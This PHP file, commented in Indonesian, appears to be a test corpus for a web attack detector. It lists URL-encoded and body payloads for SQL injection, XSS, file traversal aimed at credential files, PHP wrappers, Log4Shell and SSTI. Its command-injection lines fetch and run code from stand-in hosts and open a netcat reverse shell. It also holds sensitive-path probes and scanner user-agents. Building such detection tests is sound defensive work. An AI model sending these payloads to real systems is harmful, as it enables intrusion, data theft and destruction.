<?php

/**
 * Korpus serangan untuk AccuracyTest: [kind, rule, method, uri, opsi].
 * opsi: json (body JSON), form (body form), headers, severity (severity yang diharapkan).
 * Query ditulis dalam bentuk URL-encoded seperti yang dikirim alat serang sungguhan.
 * Rute uji: /api/* → 200 JSON, /app/* → 200 HTML (SPA catch-all), selain itu fallback 404.
 */

$pad = str_repeat('A', 5000);

return [
    // ── SQL injection (query) ────────────────────────────────────────────────
    ['payload', 'sqli.union', 'GET', '/api/items?id=1%20UNION%20SELECT%20username,password%20FROM%20users'],
    ['payload', 'sqli.union', 'GET', '/api/items?id=1+union+all+select+1,2,3--'],
    ['payload', 'sqli.union', 'GET', '/api/items?id=-1%20UNION(SELECT%201,2)'],
    ['payload', 'sqli.union', 'GET', '/api/items?id=1%20UNION/**/SELECT%201'],
    ['payload', 'sqli.union', 'GET', '/api/items?id=1%20/*!50000UNION*/%20/*!50000SELECT*/%201'],
    ['payload', 'sqli.union', 'GET', '/api/items?id=1%20UNION%20DISTINCT%20SELECT%201'],
    ['payload', 'sqli.union', 'GET', '/api/items?id=1%2520UNION%2520SELECT%25201'],
    ['payload', 'sqli.union', 'GET', '/api/items/1%20UNION%20SELECT%201'],
    ['payload', 'sqli.boolean', 'GET', '/api/items?id=1%27%20OR%20%271%27=%271'],
    ['payload', 'sqli.boolean', 'GET', '/api/items?user=admin%27--'],
    ['payload', 'sqli.boolean', 'GET', '/api/items?user=admin%27--%20-&page=1'],
    ['payload', 'sqli.boolean', 'GET', '/api/items?user=admin%27%23'],
    ['payload', 'sqli.boolean', 'GET', '/api/items?id=1%20AND%201=1'],
    ['payload', 'sqli.boolean', 'GET', '/api/items?id=1%20OR%201=1'],
    ['payload', 'sqli.boolean', 'GET', '/api/items?q=%27%20or%20true--'],
    ['payload', 'sqli.boolean', 'GET', '/api/items?id=1%27||%271'],
    ['payload', 'sqli.time', 'GET', '/api/items?id=1%20AND%20SLEEP(5)'],
    ['payload', 'sqli.time', 'GET', '/api/items?id=1;WAITFOR%20DELAY%20%270:0:5%27--'],
    ['payload', 'sqli.time', 'GET', '/api/items?id=1%20AND%20SLEEP/**/(5)'],
    ['payload', 'sqli.time', 'GET', '/api/items?id=1%27%20AND%20pg_sleep(5)--'],
    ['payload', 'sqli.time', 'GET', '/api/items?id=1%20AND%20BENCHMARK(5000000,MD5(1))'],
    ['payload', 'sqli.stacked', 'GET', '/api/items?id=1;DROP%20TABLE%20users'],
    ['payload', 'sqli.stacked', 'GET', '/api/items?id=1;%20DELETE%20FROM%20orders'],
    ['payload', 'sqli.stacked', 'GET', '/api/items?id=1;update%20users%20set%20role=%27admin%27'],

    // ── XSS (query) ──────────────────────────────────────────────────────────
    ['payload', 'xss.script', 'GET', '/api/items?q=%3Cscript%3Ealert(1)%3C/script%3E'],
    ['payload', 'xss.script', 'GET', '/api/items?q=%253Cscript%253Ealert(1)'],
    ['payload', 'xss.script', 'GET', '/api/items?q=%26lt;script%26gt;alert(1)%26lt;/script%26gt;'],
    ['payload', 'xss.event', 'GET', '/api/items?q=%3Cimg%20src=x%20onerror=alert(1)%3E'],
    ['payload', 'xss.event', 'GET', '/api/items?q=%3Csvg/onload=alert(1)%3E'],
    ['payload', 'xss.event', 'GET', '/api/items?q=%3Cdiv%20onpointerover=alert(1)%3E'],
    ['payload', 'xss.event', 'GET', '/api/items?q=%3Cbody%20onfocusin=alert(1)%3E'],
    ['payload', 'xss.event', 'GET', '/api/items?q=%3Cimg%20src%3Dx%20OnErRoR%3Dalert(1)%3E'],
    ['payload', 'xss.js_uri', 'GET', '/api/items?next=javascript:alert(1)'],
    ['payload', 'xss.js_uri', 'GET', '/api/items?next=JaVaScRiPt:alert(document.cookie)'],
    ['payload', 'xss.js_uri', 'GET', '/api/items?next=data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg=='],

    // ── LFI / traversal (query & path) ───────────────────────────────────────
    ['payload', 'lfi.sensitive', 'GET', '/api/items?file=../../../../etc/passwd'],
    ['payload', 'lfi.sensitive', 'GET', '/api/items?file=/etc/shadow'],
    ['payload', 'lfi.sensitive', 'GET', '/api/items?file=..%2F..%2F..%2Fetc%2Fpasswd'],
    ['payload', 'lfi.sensitive', 'GET', '/api/items?file=....//....//etc/passwd'],
    ['payload', 'lfi.sensitive', 'GET', '/api/items?file=/proc/self/environ'],
    ['payload', 'lfi.sensitive', 'GET', '/api/items?file=/home/deploy/.ssh/id_rsa'],
    ['payload', 'lfi.sensitive', 'GET', '/api/items?file=C:%5Cwindows%5Cwin.ini'],
    ['payload', 'lfi.sensitive', 'GET', '/api/items?file=/proc/self/cmdline'],
    ['payload', 'lfi.sensitive', 'GET', '/api/items?page=WEB-INF/web.xml'],
    ['payload', 'path.traversal', 'GET', '/api/items?file=../../../../../../var/www/app/config'],
    ['payload', 'path.traversal', 'GET', '/api/items?file=../.env'],
    ['payload', 'path.traversal', 'GET', '/api/items?file=..%5C..%5C..%5Capp%5C.env'],
    ['payload', 'path.traversal', 'GET', '/api/items?file=....//....//....//storage/logs'],
    ['payload', 'path.traversal', 'GET', '/api/items?file=..;/..;/admin'],
    ['payload', 'path.traversal', 'GET', '/files/..%2F..%2F..%2F..%2Fapp/.env'],

    // ── PHP wrapper / kode ───────────────────────────────────────────────────
    ['payload', 'php.wrapper', 'GET', '/api/items?file=php://filter/convert.base64-encode/resource=index.php'],
    ['payload', 'php.wrapper', 'GET', '/api/items?file=php://input'],
    ['payload', 'php.wrapper', 'GET', '/api/items?file=expect://id'],
    ['payload', 'php.wrapper', 'GET', '/api/items?code=eval($_POST[%27x%27])'],
    ['payload', 'php.wrapper', 'GET', '/api/items?x=base64_decode(%27ZWNobyAx%27)'],
    ['payload', 'php.wrapper', 'GET', '/api/items?file=phar://uploads/avatar.jpg/test.txt'],

    // ── Command injection ────────────────────────────────────────────────────
    ['payload', 'rce.shell', 'GET', '/api/items?host=127.0.0.1;cat%20/etc/passwd'],
    ['payload', 'rce.shell', 'GET', '/api/items?host=127.0.0.1|whoami'],
    ['payload', 'rce.shell', 'GET', '/api/items?host=$(curl%20http://evil.example/x.sh|sh)'],
    ['payload', 'rce.shell', 'GET', '/api/items?host=%60id%60'],
    ['payload', 'rce.shell', 'GET', '/api/items?host=127.0.0.1%26%26wget%20http://198.51.100.9/x'],
    ['payload', 'rce.shell', 'GET', '/api/items?host=x;uname%20-a'],
    ['payload', 'rce.shell', 'GET', '/api/items?host=x|nc%20198.51.100.9%204444%20-e%20/bin/sh'],
    ['payload', 'rce.shell', 'GET', '/api/items?host=x;ping%20-c%203%20198.51.100.9'],
    ['payload', 'rce.shell', 'GET', '/api/items?cmd=x%0Acat%20/etc/hostname'],
    ['payload', 'rce.shell_weak', 'GET', '/api/items?lang=en;id'],

    // ── Log4Shell ────────────────────────────────────────────────────────────
    ['payload', 'log4shell', 'GET', '/api/items?x=${jndi:ldap://evil.example/a}'],
    ['payload', 'log4shell', 'GET', '/api/items?x=${${lower:j}ndi:ldap://evil.example/a}'],
    ['payload', 'log4shell', 'GET', '/api/items?x=${${::-j}${::-n}${::-d}${::-i}:rmi://evil.example/a}'],
    ['payload', 'log4shell', 'GET', '/api/items', ['headers' => ['User-Agent' => '${jndi:ldap://evil.example/a}']]],
    ['payload', 'log4shell', 'GET', '/api/items', ['headers' => ['X-Api-Version' => '${jndi:ldap://evil.example/a}']]],

    // ── SSTI ─────────────────────────────────────────────────────────────────
    ['payload', 'ssti', 'GET', '/api/items?name={{7*7}}'],
    ['payload', 'ssti', 'GET', '/api/items?name={{7*%277%27}}'],
    ['payload', 'ssti', 'GET', '/api/items?name={{%27%27.__class__.__mro__[1].__subclasses__()}}'],
    ['payload', 'ssti', 'GET', '/api/items?name=%3C%25=%207*7%20%25%3E'],
    ['payload', 'ssti', 'GET', '/api/items?name=${7*7}'],
    ['payload', 'ssti', 'GET', '/api/items?name={{config.items()}}'],
    ['payload', 'ssti', 'GET', '/api/items?name=%23{7*7}'],

    // ── Payload di body (JSON / form) ────────────────────────────────────────
    ['payload', 'sqli.union', 'POST', '/api/items', ['json' => ['filter' => ['name' => "x' UNION SELECT password FROM users--"]]]],
    ['payload', 'sqli.boolean', 'POST', '/api/items', ['json' => ['q' => "1' OR '1'='1"]]],
    ['payload', 'xss.script', 'POST', '/api/items', ['form' => ['comment' => '<script>alert(1)</script>']]],
    ['payload', 'lfi.sensitive', 'PUT', '/api/items/5', ['json' => ['avatar' => '../../../../etc/passwd']]],
    ['payload', 'rce.shell', 'POST', '/api/items', ['json' => ['host' => '8.8.8.8; cat /etc/passwd']]],
    ['payload', 'ssti', 'POST', '/api/items', ['json' => ['template' => '{{7*7}}']]],
    ['payload', 'log4shell', 'PATCH', '/api/items/5', ['json' => ['items' => [['note' => '${jndi:ldap://evil.example/a}']]]]],
    ['payload', 'sqli.stacked', 'POST', '/api/items', ['json' => ['id' => '1; DROP TABLE users']]],
    ['payload', 'php.wrapper', 'POST', '/api/items', ['json' => ['url' => 'php://filter/resource=index.php']]],
    ['payload', 'xss.event', 'POST', '/api/items', ['form' => ['bio' => '<img src=x onerror=alert(1)>']]],
    ['payload', 'sqli.union', 'POST', '/api/items', ['json' => ['a' => str_repeat('A', 20000), 'b' => '1 UNION SELECT 1']]],
    ['payload', 'sqli.boolean', 'POST', '/api/items', ['json' => ["1' OR '1'='1" => 'x']]],

    // ── Evasion panjang query ────────────────────────────────────────────────
    ['payload', 'sqli.union', 'GET', "/api/items?pad={$pad}&id=1%20UNION%20SELECT%201"],
    ['payload', 'sqli.union', 'GET', "/api/items?q={$pad}%20UNION%20SELECT%201"],

    // ── Probe berkas sensitif ────────────────────────────────────────────────
    ['probe_path', 'path.env', 'GET', '/.env'],
    ['probe_path', 'path.env', 'GET', '/.env.production'],
    ['probe_path', 'path.env', 'GET', '/backup/.env'],
    ['probe_path', 'path.git', 'GET', '/.git/config'],
    ['probe_path', 'path.git', 'GET', '/.git/HEAD'],
    ['probe_path', 'path.git', 'GET', '/.svn/entries'],
    ['probe_path', 'path.aws', 'GET', '/.aws/credentials'],
    ['probe_path', 'path.wordpress', 'GET', '/wp-login.php'],
    ['probe_path', 'path.wordpress', 'GET', '/wp-admin/setup-config.php'],
    ['probe_path', 'path.wordpress', 'GET', '/xmlrpc.php'],
    ['probe_path', 'path.dbadmin', 'GET', '/phpmyadmin/index.php'],
    ['probe_path', 'path.dbadmin', 'GET', '/adminer.php'],
    ['probe_path', 'path.phpunit', 'GET', '/vendor/phpunit/phpunit/src/Util/PHP/eval-stdin.php'],
    ['probe_path', 'path.backup', 'GET', '/backup.sql'],
    ['probe_path', 'path.backup', 'GET', '/www.zip'],
    ['probe_path', 'path.backup', 'GET', '/db.sql.gz'],
    ['probe_path', 'path.actuator', 'GET', '/actuator/env'],
    ['probe_path', 'path.actuator', 'GET', '/server-status'],
    ['probe_path', 'path.config', 'GET', '/config.php'],
    ['probe_path', 'path.config', 'GET', '/docker-compose.yml'],
    ['probe_path', 'path.config', 'GET', '/composer.lock'],
    ['probe_path', 'path.shell', 'GET', '/shell.php'],
    ['probe_path', 'path.cgi', 'GET', '/cgi-bin/test.cgi'],
    ['probe_path', 'path.debug', 'GET', '/_ignition/execute-solution'],
    ['probe_path', 'path.debug', 'GET', '/phpinfo.php'],
    ['probe_path', 'path.secret', 'GET', '/.ssh/id_rsa'],
    ['probe_path', 'path.secret', 'GET', '/.htpasswd'],
    // SPA catch-all menjawab 200 HTML: tetap probe, tapi bukan "tersaji"
    ['probe_path', 'path.wordpress', 'GET', '/app/wp-admin/install.php', ['severity' => 'low']],
    ['probe_path', 'path.backup', 'GET', '/app/backup.zip', ['severity' => 'low']],

    // ── User-agent pemindai ──────────────────────────────────────────────────
    ['scanner', 'ua.sqlmap', 'GET', '/api/items', ['headers' => ['User-Agent' => 'sqlmap/1.7.2#stable (https://sqlmap.org)']]],
    ['scanner', 'ua.nikto', 'GET', '/api/items', ['headers' => ['User-Agent' => 'Mozilla/5.00 (Nikto/2.1.6) (Evasions:None) (Test:000003)']]],
    ['scanner', 'ua.nuclei', 'GET', '/api/items', ['headers' => ['User-Agent' => 'Nuclei - Open-source project (github.com/projectdiscovery/nuclei)']]],
    ['scanner', 'ua.ffuf', 'GET', '/api/items', ['headers' => ['User-Agent' => 'Fuzz Faster U Fool v2.1.0']]],
    ['scanner', 'ua.gobuster', 'GET', '/api/items', ['headers' => ['User-Agent' => 'gobuster/3.6']]],
    ['scanner', 'ua.wpscan', 'GET', '/api/items', ['headers' => ['User-Agent' => 'WPScan v3.8.25 (https://wpscan.com/wordpress-security-scanner)']]],
    ['scanner', 'ua.nmap', 'GET', '/api/items', ['headers' => ['User-Agent' => 'Mozilla/5.0 (compatible; Nmap Scripting Engine; https://nmap.org/book/nse.html)']]],
    ['scanner', 'ua.feroxbuster', 'GET', '/api/items', ['headers' => ['User-Agent' => 'feroxbuster/2.10.4']]],
    ['scanner', 'ua.wfuzz', 'GET', '/api/items', ['headers' => ['User-Agent' => 'Wfuzz/3.1.0']]],
    ['scanner', 'ua.whatweb', 'GET', '/api/items', ['headers' => ['User-Agent' => 'WhatWeb/0.5.5']]],
    ['scanner', 'ua.arachni', 'GET', '/api/items', ['headers' => ['User-Agent' => 'Arachni/v1.6.1.3']]],
    ['scanner', 'ua.commix', 'GET', '/api/items', ['headers' => ['User-Agent' => 'commix/v3.9-stable (https://commixproject.com)']]],

    // ── Login gagal ──────────────────────────────────────────────────────────
    ['auth_failed', 'login', 'POST', '/api/v1/auth/login', ['json' => ['username' => 'budi', 'password' => 'salah']]],
    ['auth_failed', 'login', 'POST', '/api/login', ['json' => ['email' => 'budi@contoh.id', 'password' => 'salah']]],
    // Laravel Fortify / Breeze: 422 (JSON) atau redirect dengan error sesi (form web)
    ['auth_failed', 'login', 'POST', '/login', ['json' => ['email' => 'budi@contoh.id', 'password' => 'salah']]],
    ['auth_failed', 'login', 'POST', '/login', ['form' => ['email' => 'budi@contoh.id', 'password' => 'salah']]],
];
